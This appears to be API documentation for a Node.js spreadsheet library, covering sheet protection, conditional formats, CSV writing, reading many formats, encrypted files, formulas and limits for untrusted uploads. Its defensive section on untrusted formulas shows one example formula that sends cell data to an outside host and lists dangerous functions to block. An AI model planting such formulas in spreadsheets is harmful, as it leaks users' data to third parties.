**Sheet protection is not security.** It stops an accident. Each person can remove it, and each program can read the cells. To protect the content, use `password`. The option `protection.password` and the option `password` are different: see [Write a file with a password](#write-a-file-with-a-password).

- **Value.** `true` protects without a password. `false` and `undefined` do not protect. An object can have `password` and `allow`.
- **Password.** `protection.password` has 1 to 255 UTF-16 units. Excel asks for it when a person removes the protection. It does not stop a person who opens the file. `undefined` protects without a password. `null` and `''` cause a `TypeError`.
- **One sheet.** Each sheet has its own protection. `createXlsxWriter` sets it for the first sheet, and `addSheet` for a new sheet. `csvToXlsx`, `jsonToXlsx` and `xlsToXlsx` take the option too, and each new sheet of `sheetOverflow` gets it. The protection of a source sheet is not copied.
- **Other functions.** The `convert` functions, `createStreamProcessor`, `createWriter` of a template and the command line do not have this option.

All actions of `allow` are `false` by default, except the two that select cells.

| Name in `allow` | With `true`, a person can |
|---|---|
| `formatCells`, `formatColumns`, `formatRows` | Format cells, columns or rows. |
| `insertColumns`, `insertRows`, `insertHyperlinks` | Insert columns, rows or links. |
| `deleteColumns`, `deleteRows` | Take out columns or rows. |
| `sort` | Sort a range of unlocked cells. |
| `autoFilter` | Use the filter buttons. |
| `pivotTables` | Use pivot tables. |
| `editObjects`, `editScenarios` | Change pictures, charts and other objects, or scenarios. |
| `selectLockedCells`, `selectUnlockedCells` | Select these cells. The default is `true`. |

To unlock cells, use one of these:

| Cells | How |
|---|---|
| One cell of `writeRows` | `style: { locked: false }` |
| The data cells of a column of `writeObjects` | `style: { locked: false }` in the column |
| A column of the sheet | `columns: [{ locked: false }]` |
| A cell or a row of HTML | `data-locked="false"` on `<td>`, `<th>` or `<tr>` |

- A cell has priority over its row, and a row has priority over its column. `locked: true` and `data-locked="true"` lock a cell again.
- `locked` has an effect only on a sheet with `protection`.
- `columns` unlocks the cells that the writer makes in the column, also the header cell. A cell that the writer does not write stays locked, for example a cell below the last row.
- Unlock all columns of a merged cell. With one locked column in it, Excel takes a new value but does not clear the cell.

Sort and filter:

- Excel sorts a range on a protected sheet only when each cell of the range is unlocked. `allow: { sort: true }` alone is often not enough.
- The filter buttons do not work on a protected sheet without `allow: { autoFilter: true }`.
- With `selectUnlockedCells: false`, Excel does not let a person select any cell.

A filled template keeps the protection of the template and the unlocked cells of the marked row.

The writer computes the hash of a password with 100,000 rounds of SHA-512. It does this one time for sheets that follow each other with the same password.

**Not supported:** protection of the workbook structure, protected ranges and hidden formulas.

### Conditional formats

The option `conditionalFormats` changes how cells look, from their value. Excel applies the rules, so they follow each later change of a value.

```ts
import { createXlsxWriter } from '@faber-eng/xlsx-tools'

const writer = createXlsxWriter('sales.xlsx', {
    conditionalFormats: [
        { type: 'cellValue', range: 'B2:B', operator: 'greaterThan', value: 1000, style: { color: '#9c0006', backgroundColor: '#ffc7ce' } },
        { type: 'colorScale', range: 'C2:C', min: { color: '#f8696b' }, mid: { type: 'percentile', value: 50, color: '#ffeb84' }, max: { color: '#63be7b' } },
        { type: 'dataBar', range: 'D2:D', color: '#638ec6' }
    ]
})
await writer.writeObjects([
    { region: 'North', sales: 1500, score: 71, stock: 12 },
    { region: 'South', sales: 800, score: 44, stock: 30 }
])
await writer.end()
```

| `type` | What it does | Settings |
|---|---|---|
| `cellValue` | A cell that matches the rule gets a style. | `range`, `operator`, `value`, `value2`, `style`, `stopIfTrue` |
| `colorScale` | Each cell gets a fill color between 2 or 3 colors, from its value. | `range`, `min`, `mid`, `max` |
| `dataBar` | Each cell gets a bar. A larger value gives a longer bar. | `range`, `color` |

**Order.** The first rule of the list is the strongest. A rule has priority over the style of the cell.

**Ranges.**

| `range` | Cells |
|---|---|
| `'C2:E50'` | These cells. |
| `'C2:C'`, `'C2:E'` | From row 2 to the last row of the sheet. The writer knows this row when it completes the sheet. |
| `['A2:A', 'C2:C']` | A list of 1 to 64 ranges. |

- The writer leaves out an open range that starts below the last row. It leaves out a rule with no range left.
- A relative reference in a formula, such as `H1`, counts from the top left corner of the box around all ranges of the rule. With a list of ranges, use absolute references such as `$H$1`.

**Operators** of `cellValue`:

| `operator` | The rule matches a cell that is |
|---|---|
| `lessThan`, `lessThanOrEqual` | Less than `value`, or also equal to it. |
| `greaterThan`, `greaterThanOrEqual` | More than `value`, or also equal to it. |
| `equal`, `notEqual` | Equal to `value`, or not equal to it. |
| `between` | From `value` to `value2`. |
| `notBetween` | Outside of `value` to `value2`. |

**Values.** `value` and `value2` are one of these:

- A number. Its size must be less than 1e308. A number other than 0 with a size below 2.2250738585072014e-308 is an `Error`.
- A text of 255 characters at most. Excel ignores the case when it compares texts.
- `true` or `false`.
- A `Date` from 1900-03-01. It uses the `dateTimeZone` of the writer.
- `{ formula: '$H$1' }`, with or without the leading `=`. A string without `formula` is always a text.

**Style.** `style` has one or more of `color`, `backgroundColor`, `fontWeight` (`'normal'` or `'bold'`), `italic`, `underline` and `strike`. A color is hex text: `#rgb`, `#rrggbb` or `#aarrggbb`, with or without `#`. A color name is an `Error`. `stopIfTrue: true` stops the rules below this one for a cell that matches. Only `cellValue` has it.

**Points** of `colorScale`. `min` and `max` are necessary, and `mid` is optional. Each point has a `color` and these settings:

| `type` | `value` | Where |
|---|---|---|
| `'min'` | none | `min` only. It is the default there. |
| `'max'` | none | `max` only. It is the default there. |
| `'num'` | A number or a `Date` | Each point |
| `'percent'` | A number | Each point |
| `'percentile'` | A number from 0 to 100 | Each point |
| `'formula'` | `{ formula }` | Each point |

**Sheets and functions.** `createXlsxWriter` sets the rules of the first sheet, and `addSheet` sets the rules of a new sheet. `csvToXlsx`, `jsonToXlsx` and `xlsToXlsx` take the option too. Each new sheet of `sheetOverflow` gets the rules, with its own last row. The rules of a source file are not copied. The `convert` functions, `createStreamProcessor`, `createWriter` of a template and the command line do not have this option. The rules of a template move and grow with the area.

Know these points:

- **A formula from a stranger.** The library does not parse a formula. With a wrong formula, Excel can refuse to open the file. Do not put text from a person you do not trust into `{ formula }`. This is the same risk as with `formula()`.
- **Limits of a formula.** Excel refuses a file with a text of more than 255 characters inside a formula. The file format specification forbids unions, array constants and references to other files in the newer form of a rule. Do not use them.
- **Not supported:** icon sets, top 10 rules, text rules, formula rules, and the data bar of Excel 2010 (solid fill, negative axis).
- **Data bars** look like the bars of Excel 2007. The bar has a gradient, and the smallest value still has a short bar.

### Write a CSV file

`createCsvWriter` writes rows to a CSV file or to a `Writable`, for example an HTTP response. It writes each row at once, so memory stays flat for any number of rows.

```ts
import { createCsvWriter } from '@faber-eng/xlsx-tools'

const writer = createCsvWriter('customers.csv')
await writer.addRow(['ID', 'Name', 'Joined'])
for (const customer of customers) {
    await writer.addRow([customer.id, customer.name, customer.joined])
}
const result = await writer.end()
console.log(result.rows, result.bytes)
```

- `await` each call. The promise waits for the output when the output is slow. Without `await`, your rows wait in memory.
- A value can be a string, a number, a bigint, a boolean, a `Date`, `null` or `undefined`. The text of a value is the same as in `xlsxToCsv`. See [From .xlsx to CSV](#from-xlsx-to-csv). `null` and `undefined` are empty fields. `NaN` and `Infinity` are the text `NaN` and `Infinity`. An invalid `Date` is an empty field. Any other value causes a `ConvertError` with the code `BAD_VALUE`.
- A field has quotes when it contains the delimiter, `"`, CR or LF, or has a space at the start or at the end. A `"` becomes `""`.
- `escapeFormulas` is on by default. A text that starts with `=`, `+`, `-`, `@`, a tab or a CR gets a `'` at the start. Numbers, bigints, booleans and dates are not changed, so the number `-5` stays `-5`. Set `escapeFormulas: false` when the text does not come from users and you need the exact text.
- A row has 16,384 fields at most. A longer row causes a `ConvertError` with the code `TOO_MANY_FIELDS`.
- After `end()`, after `abort()` and after an error, each call rejects. After an error, an old file at the path does not change, and the writer destroys an output stream.
- Call `abort(error)` when your own code fails. An old file at the path does not change. An output stream gets the error. After `end()`, `abort()` does nothing, so the complete file stays.

### Read files

The reader streams an `.xlsx` file, an `.xls` file, an `.ods` file, an HTML table file, a SpreadsheetML 2003 file or a tab-separated text file. It gives one row at a time. Memory does not grow with the number of rows.

```ts
import { readRows, readObjects, openWorkbook } from '@faber-eng/xlsx-tools'

for await (const row of readRows('in.xlsx', { sheet: 'Orders' })) {
    row.number   // the Excel row number, from 1
    row.values   // string | number | boolean | Date | null. Index 0 is column A.
}

for await (const order of readObjects('in.xlsx')) {
    console.log(order.Name, order.Amount)   // the keys come from the header row
}

const workbook = await openWorkbook(buffer)
try {
    console.log(workbook.sheets)            // [{ name, index, state, type }]
    for await (const row of workbook.rows('Orders')) { /* ... */ }
} finally {
    await workbook.close()
}
```

The signatures:

```ts
readRows(source: XlsxSource, options?: ReadRowsOptions): ReadStream<ReadRow>
readObjects(source: XlsxSource, options?: ReadObjectsOptions): ReadStream<ReadObject>
openWorkbook(source: XlsxSource, options?: OpenWorkbookOptions): Promise<XlsxWorkbook>

interface ReadStream<T> extends AsyncGenerator<T, void, undefined> {
    toArray(options?: { maxRows?: number }): Promise<T[]>
}
```

A `ReadStream` is an async generator. `for await`, `next()` and `[Symbol.asyncIterator]()` work as before. `workbook.rows()` and `workbook.objects()` also give a `ReadStream`.

`source` is a file path, a `Buffer`, a `Uint8Array` or a Node.js `Readable`. For a `Readable`, the reader copies the stream to a temporary file in `os.tmpdir()` and reads that file. It removes the file when the loop ends, when you `break`, and when an error occurs. The temporary file uses disk, not memory. For a file with a password, the copy holds the encrypted bytes. The reader writes no decrypted byte to the disk. An `.xls` file needs this copy, because its tables can be at the end of the file. Use a file path or a `Buffer` when you can.

The reader finds the format from the first bytes of the file, not from its name. A file with the wrong extension works. `workbook.format` is `'xlsx'`, `'xls'`, `'ods'`, `'html'`, `'spreadsheetml'` or `'tsv'`. `'xls'` means Excel 97-2003 (BIFF8). See [Read an .xls file](#read-an-xls-file), [Read an .ods file](#read-an-ods-file) and [Read HTML tables, SpreadsheetML and tab-separated text](#read-html-tables-spreadsheetml-and-tab-separated-text).

A `break`, a `return` or an error closes the file and all streams. Use `for await` for a large sheet. Do not put all rows of a large sheet into one array, because then memory grows with the file.

#### Collect a small sheet with toArray

`.toArray()` reads the sheet to the end and gives all rows in an array. `readRows(...).toArray()` gives `ReadRow[]`. `readObjects(...).toArray()` gives `ReadObject[]`. The same method is on `workbook.rows()` and `workbook.objects()`.

```ts
const products = await readObjects('orders.xlsx', { sheet: 'Products' }).toArray()
const rows = await readRows('orders.xlsx', { sheet: 'Products' }).toArray({ maxRows: 5000 })
```

- **Memory.** The whole sheet stays in memory. The array holds one object for each row, and each row holds its cells. Memory grows with the size of the sheet. Use `.toArray()` only for a sheet that you know is small.
- **Limit.** `maxRows` is 100,000 by default. It must be a whole number from 1 to 1,048,576. Another value is a `TypeError`.
- **Past the limit.** The reader stops at once and closes the source. It does not read the rest of the file. It throws an `XlsxReadError` with the code `LIMIT`. The message tells you to set a higher `maxRows` or to use `for await`.
- **Close.** `.toArray()` closes the file when it ends and when the read fails, as `for await` does. A bad `maxRows` causes the `TypeError` before the reader opens the source. Then the reader does not close a stream that you give it, so close the stream yourself.

#### A small lookup sheet and a large data sheet

A workbook can have a small sheet of prices and a large sheet of orders. Put the small sheet into a `Map` with `.toArray()`. Then stream the large sheet from the same open workbook. `openWorkbook` reads a stream source one time, so this also works for an upload.

```ts
import { openWorkbook } from '@faber-eng/xlsx-tools'

const workbook = await openWorkbook(upload)
try {
    const priceBySku = new Map()
    const products = await workbook.objects('Products').toArray()
    for (let index = 0; index < products.length; index++) {
        priceBySku.set(products[index].SKU, products[index].Price)
    }

    for await (const order of workbook.objects('Orders')) {
        const price = priceBySku.get(order.SKU)
    }
} finally {
    await workbook.close()
}
```

The `Products` sheet is in memory. The `Orders` sheet streams, one row at a time.

`type` is `'worksheet'`, `'chartsheet'` or `'other'`. Only a worksheet has rows. `'other'` is a macro sheet, a dialog sheet or a sheet with no part in the file. `rows()` of a sheet that is not a worksheet causes `UNSUPPORTED`. To read all sheets, skip the sheets that are not worksheets. Without a `sheet` option, the reader reads the first worksheet.

`readObjects` uses the header row for the keys. An empty header gives the column letter, for example `C`. A duplicate header gives `name_2`, `name_3`. Cells after the last header are not in the object. The reader skips rows before the header and rows with no value.

Options: see [Read options](#read-options). Values: see [Values](#values). For a server, see [Read files from users](#read-files-from-users).

#### Read a file in another encoding

A Shift_JIS, GBK, Big5, EUC-KR or ISO-8859-2 file often has no declaration. Set `encoding`. A byte order mark still wins.

```ts
for await (const row of readRows('orders-jp.txt', { encoding: 'shift_jis' })) {
    console.log(row.values)
}
```

An HTML file with `<meta charset="shift_jis">` and a SpreadsheetML file with an XML declaration need no option. The option has no effect on `.xlsx`, `.xls` and `.ods` files. A label that the reader does not know is a `TypeError`. See [Text encodings](#text-encodings).

#### Read an .xls file

The reader opens Excel 97-2003 files (BIFF8). These rules apply:

- **Format.** An `.xls` sheet has a fixed size. A cell past the last column causes `BAD_XLS`. See [Limits](#limits).
- **Not supported.** Excel 5.0 and 95 files (BIFF5), and Excel 2.x to 4.x files, cause `UNSUPPORTED`. Open the file in Excel and save it as `.xlsx`.
- **Passwords.** The reader opens a file with an RC4 password. See [Read a file with a password](#read-a-file-with-a-password).
- **HTML, XML and text with an `.xls` name.** Some programs save an HTML table, a SpreadsheetML 2003 file or tab-separated text with an `.xls` name. The reader opens them. See [Read HTML tables, SpreadsheetML and tab-separated text](#read-html-tables-spreadsheetml-and-tab-separated-text).
- **Sheets.** `sheets` lists worksheets, chart sheets and macro sheets in tab order, as for the same workbook in `.xlsx`. The `type` of a chart sheet is `'chartsheet'`, and of a macro sheet `'other'`. `rows()` of a chart sheet or a macro sheet causes `UNSUPPORTED`. A VBA module is not a sheet and is not listed.
- **Row order.** Excel writes the cells of a row together. Other programs can write them in another order. The reader sorts a window of rows. See [Limits](#limits). A cell for a row that the reader already gave causes `UNSUPPORTED`. Open the file in Excel and save it again. Then the reader can read it.
- **Not read.** Formula text, styles, merged cells, rich text runs, phonetic text, charts and macros.

#### Read a file with a password

The reader opens `.xlsx` and `.xls` files that have a password to open. Give the password with the option `password`.

```ts
const workbook = await openWorkbook('salary.xlsx', { password: 'secret' })
try {
    for await (const row of workbook.rows()) console.log(row.values)
} finally {
    await workbook.close()
}
```

`readRows`, `readObjects`, `xlsxToCsv`, `xlsxToJson` and `openTemplate` take the same option. In `xlsToXlsx`, the option has the name `sourcePassword`, because that function also writes a workbook. There, `password` causes a `TypeError`, and `outputPassword` sets the password of the new file. On the command line, see [Command line](#command-line).

**The password of the input does not go to the output.** `xlsToXlsx` and a filled template write a file without a password, also when the input has one. To protect the output, see [Write a file with a password](#write-a-file-with-a-password).

| File | What the reader opens |
|---|---|
| `.xlsx`, Excel 2010 and later | AES with a key of 128, 192 or 256 bits and SHA-1, SHA-256, SHA-384 or SHA-512 (agile encryption) |
| `.xlsx`, Excel 2007 | AES with a key of 128, 192 or 256 bits and SHA-1 (standard encryption) |
| `.xls`, Excel 97-2003 | RC4 and RC4 CryptoAPI, with a key of 40 to 128 bits |

- **The password.** It has 1 to 255 UTF-16 units. Another value causes a `TypeError`, before the reader opens the source. The library does not normalize the text: an `é` as one character and an `é` as two characters are different passwords.
- **Errors.** A file with a password and no option causes `ENCRYPTED`. A wrong password causes `WRONG_PASSWORD`. A file without a password opens too, and the reader then ignores the option.
- **The password `VelvetSweatshop`.** Excel encrypts some files that have no password to open with this password, for example an `.xls` workbook with a protected structure. The reader tries it, so such a file opens without the option.
- **What the reader does not open.** An `.ods` file with a password causes `ENCRYPTED`. An encrypted `.xlsx` file that holds an `.ods` file, and an `.xls` file with XOR obfuscation, cause `UNSUPPORTED`. For XOR, save the file again in Excel.
- **Key rounds.** An `.xlsx` file says how many rounds its key needs. Excel writes 100,000, which take about 0.1 s of one CPU in Node.js. The limit is 1,000,000. The event loop gets a turn after each 4,096 rounds. A server that opens files from users must limit the number of files that it opens at the same time.
- **Disk.** The reader decrypts the blocks that it reads, in memory. It writes no decrypted byte to the disk. An `.xlsx` file from a `Readable` goes to a temporary file that holds the encrypted bytes, as each stream source does.

These are the limits of the protection:

- **The password does not prove who made the file.** A person who can replace the file needs no password: a file without encryption opens, and so does a file with the password `VelvetSweatshop`.
- **Only agile encryption has a check of the content.** For such a file, the reader checks the whole file before the first row, and each block again before it decrypts it. A change of the file then causes `BAD_ZIP`. Standard encryption and RC4 have no check of the content. So a change of the file during the read can give other rows, as for a file without a password.
- **RC4 is weak, above all with a key of 40 bits.** A person who has the file can find its content.
- **The password stays in your memory.** The library cannot overwrite a JavaScript string. The library drops its reference and clears its own buffers.

#### Read an .ods file

An `.ods` file is an OpenDocument spreadsheet, for example from LibreOffice Calc. The same functions read it, with the same flat memory. `workbook.format` is `'ods'`. The reader also opens a template file (`.ots`).

- **Values.** The type of each cell is in the file. Numbers, currencies and percentages are a `number` (50% is `0.5`). Dates are a `Date`, or the Excel serial number with `dates: false`. The reader gives the exact value, not the text that the program shows. An error cell gives its text, for example `#DIV/0!`.
- **Durations.** The reader uses the style of the cell, as for an `.xlsx` file. A time cell with a format such as `[HH]:MM:SS` gives the number of days, so 36 hours is `1.5`. A time cell with another format, or with no style, gives a `Date`.
- **Text.** Paragraphs in a cell have a line feed between them. The reader keeps spaces as they are in the file. White space with a line break or a tab in the XML text becomes one space. Notes, shapes and pictures are not read.
- **Repeated cells and rows.** The format stores equal cells and equal rows one time, with a number. The reader gives each row. Repeated empty cells and rows cost nothing. A small file can hold millions of filled rows, so `maxCells` applies to each row that you get.
- **Formulas.** The reader gives the saved results, also with `formulas: true`. The formulas of `.ods` have another syntax than Excel.
- **External links.** LibreOffice keeps copies of tables from other files in an `.ods` file. These tables are not in `sheets`.
- **Many sheets.** All sheets are in one part of the file. To read a late sheet, the reader inflates the sheets before it. If this becomes too much work, the reader writes the part one time to a temporary file in `os.tmpdir()`. `close()` removes it. A `rows()` loop that is open can still give the rows that the reader already has in memory after `close()`. `readRows` and `readObjects` close the workbook for you.
- **Not checked.** If the attributes of a cell give its value, the reader does not check the text in that cell. A bad reference in that text is not an error.
- **Not supported.** An `.ods` file with a password causes `ENCRYPTED`. Flat `.fods` files, OpenOffice.org 1.x files (`.sxc`) and other OpenDocument types cause `UNSUPPORTED`. The library does not write `.ods` files. `openTemplate` takes only `.xlsx` files.

#### Read HTML tables, SpreadsheetML and tab-separated text

Many bank and ERP programs, and SAP, save a report with the name `.xls`. The file is not an Excel file. It is an HTML table, an XML file or tab-separated text. The reader finds the real format from the first bytes and reads it with the same functions and the same flat memory. `workbook.format` tells you what it found.

| Format | `workbook.format` | Sheets |
|---|---|---|
| HTML with a `<table>` | `'html'` | One sheet for each `<table>`, named `Table1`, `Table2`, and so on, in the order of the start tags. The state is `'visible'`. |
| SpreadsheetML 2003 (Excel "XML Spreadsheet 2003") | `'spreadsheetml'` | One sheet for each `Worksheet`, with its name and state. |
| Tab-separated text (Excel "Unicode Text" and "Text (Tab delimited)", SAP) | `'tsv'` | One sheet, `Sheet1`. |

**How the reader finds the format.** `PK` is `.xlsx` or `.ods`, and the entries of the zip file decide. The compound file signature is `.xls`. Then the reader looks at the first 4,096 bytes. A first element `Workbook` is SpreadsheetML. A first element such as `html`, `table`, `body`, `div` or `meta` is HTML. Text with `<table` or `<html` in the first 4,096 bytes is HTML. Text with a tab in its first line is tab-separated text. Text with a comma or a semicolon in its first line causes `UNSUPPORTED` with the hint to use `csvToXlsx`. Another XML file causes `UNSUPPORTED`.

**Encodings.** The reader reads the encodings of the [Text encodings](#text-encodings) table. The order is: byte order mark, then the `encoding` option, then the `<meta charset>` of HTML or the `encoding` of the XML declaration, then the sniff of the bytes. The labels `iso-8859-1`, `latin1` and `us-ascii` mean windows-1252, as in browsers. UTF-32, `iso-2022-jp` and other encodings cause `UNSUPPORTED` with the name of the encoding. Without a declaration, XML is UTF-8, and HTML is UTF-8 when the first 65,536 bytes are valid UTF-8, else windows-1252. A byte that the encoding cannot decode becomes U+FFFD. A NUL in HTML or tab-separated text becomes U+FFFD. A NUL in SpreadsheetML causes `BAD_XML`. A UTF-16 or multi-byte file goes through a temporary UTF-8 file. A single-byte file does not. See [Limits](#limits).

**HTML rules.**

- The reader is not a browser. It reads `<table>`, `<tr>`, `<td>`, `<th>`, `<thead>`, `<tbody>`, `<tfoot>` and `<caption>`. An unclosed `<td>` or `<tr>` ends at the next one. A `<td>` outside a row makes a row. A table in a table, with no cell between, is a sibling, as in a browser. A table in a cell is its own sheet. The text of the outer cell does not contain the text of the inner table. At most 16 tables are open at one time.
- Text in `<script>`, `<style>`, `<textarea>`, `<title>` and in comments never makes a table or a cell. If the file ends inside a comment, a declaration, a `<script>` or `<style>` element, a `<plaintext>` element or a quoted attribute value, the reader fails with `BAD_XML`. It does not drop the rest of the file in silence. An unclosed `<td>`, `<tr>` or `<table>` at the end of the file is not an error.
- Excel adds a hidden last row to a "Web Page" save, under `<![if supportMisalignedColumns]>`. It is a `<tr>` with `height=0` and `style='display:none'`, and all its cells are empty. The reader does not give this row out. Other hidden rows stay.
- A cell with `colspan` has its value in the first column. The other columns are `null`. A cell with `rowspan` covers the same column in the next rows. `colspan` stops at 1,000 and `rowspan` stops at 65,534. A span past column 16,384 stops at the last column.
- White space and `&nbsp;` in a cell become one space, and the reader removes spaces at the start and the end. `<br>` is a line feed in the same cell. The start tag and the end tag of `<p>`, `<div>` and `<li>` also end the line. A cell with no text is `null`.
- References: the 2,231 names of the WHATWG HTML standard (`&nbsp;`, `&eacute;`, `&euro;`, `&le;`, `&hearts;`, `&alpha;`), `&#65;` and `&#x41;`. Names are case sensitive. As in HTML 5, the 106 legacy names (`&amp`, `&copy`, `&AMP`) and the numeric references also work without a semicolon. An unknown name, such as `&lol9;`, stays as text. The reader expands each reference one time. There are no user entities.
- The reader never loads a file. A link, an image, a style sheet, a script and a frame stay unused. The reader uses a `<style>` element for `mso-number-format`. It does not use an external style sheet. The page of an Excel "Web Page" save has frames, and the data is in a file in the folder next to it. The reader fails with `UNSUPPORTED` and names `sheet001.htm`. Open that file. Its cells hold the text that Excel shows, for example `15/03/2021`.

**SpreadsheetML rules.** The reader gives the same rows as the same workbook saved as `.xlsx`. The types come from the file: `Number`, `String`, `Boolean`, `DateTime` and `Error`. A `DateTime` is a `Date`, or the serial number with `dates: false`. A `Number` with a date format in its style is a `Date`. With a duration format such as `[h]:mm` in the style, both give the number of days. A `DateTime` before 1900 stays text, but 1899-12-30 and 1899-12-31 hold a time only. The reader follows `ss:Parent` for 16 steps at most. `ss:Index` and `ss:Span` make gaps (`blankRows: true` shows them). `ss:MergeAcross` moves the next cell. A `Cell` with a formula gives its saved value. `Comment` and `PhoneticText` are not read. A DOCTYPE or an entity declaration causes `BAD_XML`.

**Tab-separated text.** The reader uses the rules of CSV with the tab as delimiter and no empty-line skip. A line feed in a quoted field stays in the field. Each line is a row, also an empty one.

##### Typing of HTML and tab-separated cells

These formats have no cell types, so the reader gives types with these rules, in this order. The first rule that matches wins. With `types: false`, each cell with text is a `string`.

1. `x:str` gives the text (the attribute value, or the cell text when the value is empty). `x:err` gives the error text.
2. `x:bool` gives `true` for `TRUE`, `true` and `1`, and `false` for `FALSE`, `false` and `0`.
3. `x:num` gives a number. A date format (`mso-number-format`) and `dates: true` give a `Date`.
4. The format `@` in `mso-number-format` gives the text. The inline `style` wins over the class, and the class wins over the `td` and `th` rule. The property `vnd.ms-excel.numberformat` works too.
5. `TRUE` and `FALSE` (exactly) give a `boolean`.
6. Plain numbers (`12`, `-0.5`, `1,234.56`) with 11 digits at most give a `number`. These stay text: `007`, `00.5`, `0012345678901234`, a number with 12 or more digits, `1.234,56`, `(1,234.56)`, `Rp 1.000`, `12%` and `1.2346E+12`.
7. `yyyy-mm-dd` and `yyyy-mm-dd hh:mm[:ss[.fff]]` give a `Date` (see `dateTimeZone`). A time that ends in `Z` or has an offset (`+05:30`) gives the UTC date and time, in the same way. `dd/mm/yyyy` stays text, because it is not clear.
8. Else the text.

#### Read formulas

By default, a formula cell gives its saved result. With `formulas: true`, `readRows`, `readObjects` and `workbook.rows()` give a `FormulaValue` for each formula cell. Other cells do not change.

```ts
import { readRows, FormulaValue } from '@faber-eng/xlsx-tools'

for await (const row of readRows('in.xlsx', { formulas: true })) {
    for (let column = 0; column < row.values.length; column++) {
        const value = row.values[column]
        if (value instanceof FormulaValue) {
            console.log(row.number, column, value.formula, value.result)
        }
    }
}
```

A `FormulaValue` has these fields:

| Field | Meaning |
|---|---|
| `formula` | The formula text in A1 notation, with no leading `=`, for example `SUM(B2:B9)`. The text is in en-US form: function names in English and `,` between arguments. |
| `result` | The saved result, typed as without the option: `string`, `number`, `boolean`, `Date`, an error text, or `null` when the file has no saved result. |
| `array` | Only for an array formula: the range, for example `C2:C4`. The formula is in one cell of the range. The other cells of the range give plain values. |

The type of the rows follows the option. With `formulas: true`, a cell has the type `CellValue | FormulaValue`. With no option, or with `false`, the type is `CellValue` and does not change. A variable of the type `boolean` gives the wider type.

These formats give formulas:

| Format | Formula text |
|---|---|
| `.xlsx` | Plain, shared and array formulas. The reader makes the text of each shared dependant. A cell of a data table gives its result only. |
| SpreadsheetML 2003 | `ss:Formula` in R1C1 notation. The reader converts it to A1 for the real row and column of the cell. `ss:ArrayRange` gives `array`. |
| `.xls`, `.ods`, HTML, tab-separated text | These formats accept the option and give plain values, as before. |

Rules:

- A shared formula is one master cell and many cells that use its text. The reader moves each relative reference to the row and column of the cell. A reference with `$` does not move. Text in quotes and the name in `INDIRECT("A1")` are text, so they do not move. This is the same as Excel.
- The reader keeps the master of each shared formula until its last row, so memory stays flat. The number of masters has a limit. See [Limits](#limits).
- A formula has a length limit in `.xlsx` and in SpreadsheetML (R1C1 text). This also applies to the text of a shared dependant after the shift, and to the A1 text that the reader makes from R1C1 text. The writer cannot write a longer formula, and Excel cannot open one. The formula text counts against `maxTextChars` and against the text limit of one row. See [Limits](#limits).
- The reader gives the rows to you in blocks. A block ends at the row queue limit, in cells or in characters of text, whichever comes first. Thus shared formulas that expand to long text cannot fill the memory. A row is never split. See [Limits](#limits).
- An array range must be a cell or a range such as `C2:C4`, with the formula in its top left cell. It must stay under the array range limit. A range cannot overlap another array range. A formula cannot be inside the range of another array formula. A file that breaks one of these rules causes `BAD_VALUE`, because Excel changes such a file when it opens it.
- A shared formula without a master before it, a bad `ref`, and a bad array range cause `BAD_VALUE`. Past a limit, the reader throws `LIMIT`. The error is an `XlsxReadError`. See [Errors](#errors).
- `readObjects` uses the result of a formula cell in the header row as the key.
- The speed does not change without the option. See [Performance](#read-speed-of-formulas).

##### Write the formulas again

`writeRows` and `writeObjects` accept a `FormulaValue` as the value of a cell. The writer writes a live formula with its saved result. A read, then a write of the same values keeps the formulas.

```ts
import { createXlsxWriter, readRows } from '@faber-eng/xlsx-tools'

const writer = createXlsxWriter('copy.xlsx')
const batch = []
for await (const row of readRows('in.xlsx', { formulas: true })) {
    const cells = []
    for (let column = 0; column < row.values.length; column++) {
        cells.push({ value: row.values[column] })
    }
    batch.push({ cells })
    if (batch.length === 1000) {
        await writer.writeRows(batch)
        batch.length = 0
    }
}
if (batch.length > 0) await writer.writeRows(batch)
await writer.end()
```

- The writer writes each shared formula as a plain formula in each cell.
- An array formula needs `array`. The writer writes `t="array"` and the range on the cell. The range is a cell or a range such as `C2:C4`. It must be in the sheet and have 1,048,576 cells at most. The formula must be in the top left cell of the range. Write the other cells of the range yourself, with plain values only. The writer refuses a range that overlaps an open array range, and a formula inside an open array range. It keeps one number for each column (256 KiB at most) to check this. A bad range throws an `Error`.
- A cell cannot have a `FormulaValue` and a `formula`. Use one of them.
- A formula that you write has 8,192 characters at most.

##### Formulas from a file you do not trust

A formula that you read from a file and write again is a live formula. Excel runs it when a user opens the new file. A formula such as `WEBSERVICE("https://example.com/?"&A1)` or `HYPERLINK(...)` can send data to a server or open a link. The reader never runs a formula, but the new file can.

Before you write formulas from a file you do not trust, check each one. Read the file with `formulas: true` and look at `value.formula`. Remove the cell when the text has a function that you do not allow. Examples are `WEBSERVICE`, `HYPERLINK`, `CALL`, `REGISTER`, `EXEC` or `DDE`, or an external reference such as `[1]Sheet1!A1` or `'C:\\`. Write `value.result` as a plain value instead of the `FormulaValue` to keep the result and drop the formula. The conversions (`xlsxToCsv`, `xlsxToJson`, `xlsToXlsx`) never read formulas, so they are safe for this.

##### Conversions keep the results

`xlsxToCsv`, `xlsxToJson` and `xlsToXlsx` never read formulas. They write the saved results, as before. The command line tool has no option for formulas.

### Read files from users

A small file can make much work. It can repeat one long text in many cells, or make many cell slots. Four limits have a default:

| Option | Default | What it counts |
|---|---|---|
| `maxTextChars` | 1,073,741,824 (1 GiB) | The text that the reader gives out, in UTF-16 code units. |
| `maxCells` | 500,000,000 | The cell slots that the reader gives out, or the cells that `csvToXlsx` and `jsonToXlsx` make. |
| `maxHtmlCells` | 500,000,000 | The cells that a writer makes from HTML input. |
| `maxOutputBytes` | 4,294,967,296 (4 GiB) | The bytes that `xlsxToCsv` and `xlsxToJson` write. |

`maxSourceBytes` and `maxUncompressedBytes` have no default. Each of the four limits with a default takes a higher or a lower value. `Infinity` sets no limit. Set a higher value when a trusted file is larger than a default.

**The defaults are a last stop.** A server that reads files from users must set lower values. Choose values for your largest valid file. These values are a start:

```ts
const limits = {
    maxSourceBytes: 50 * 1024 * 1024,
    maxUncompressedBytes: 500 * 1024 * 1024,
    maxTextChars: 200 * 1024 * 1024,
    maxCells: 10_000_000
}

for await (const row of readRows(upload, limits)) {
    save(row)
}
```

A conversion also takes `maxOutputBytes`:

```ts
await xlsxToCsv(upload, response, { ...limits, maxOutputBytes: 1024 * 1024 * 1024 })
```

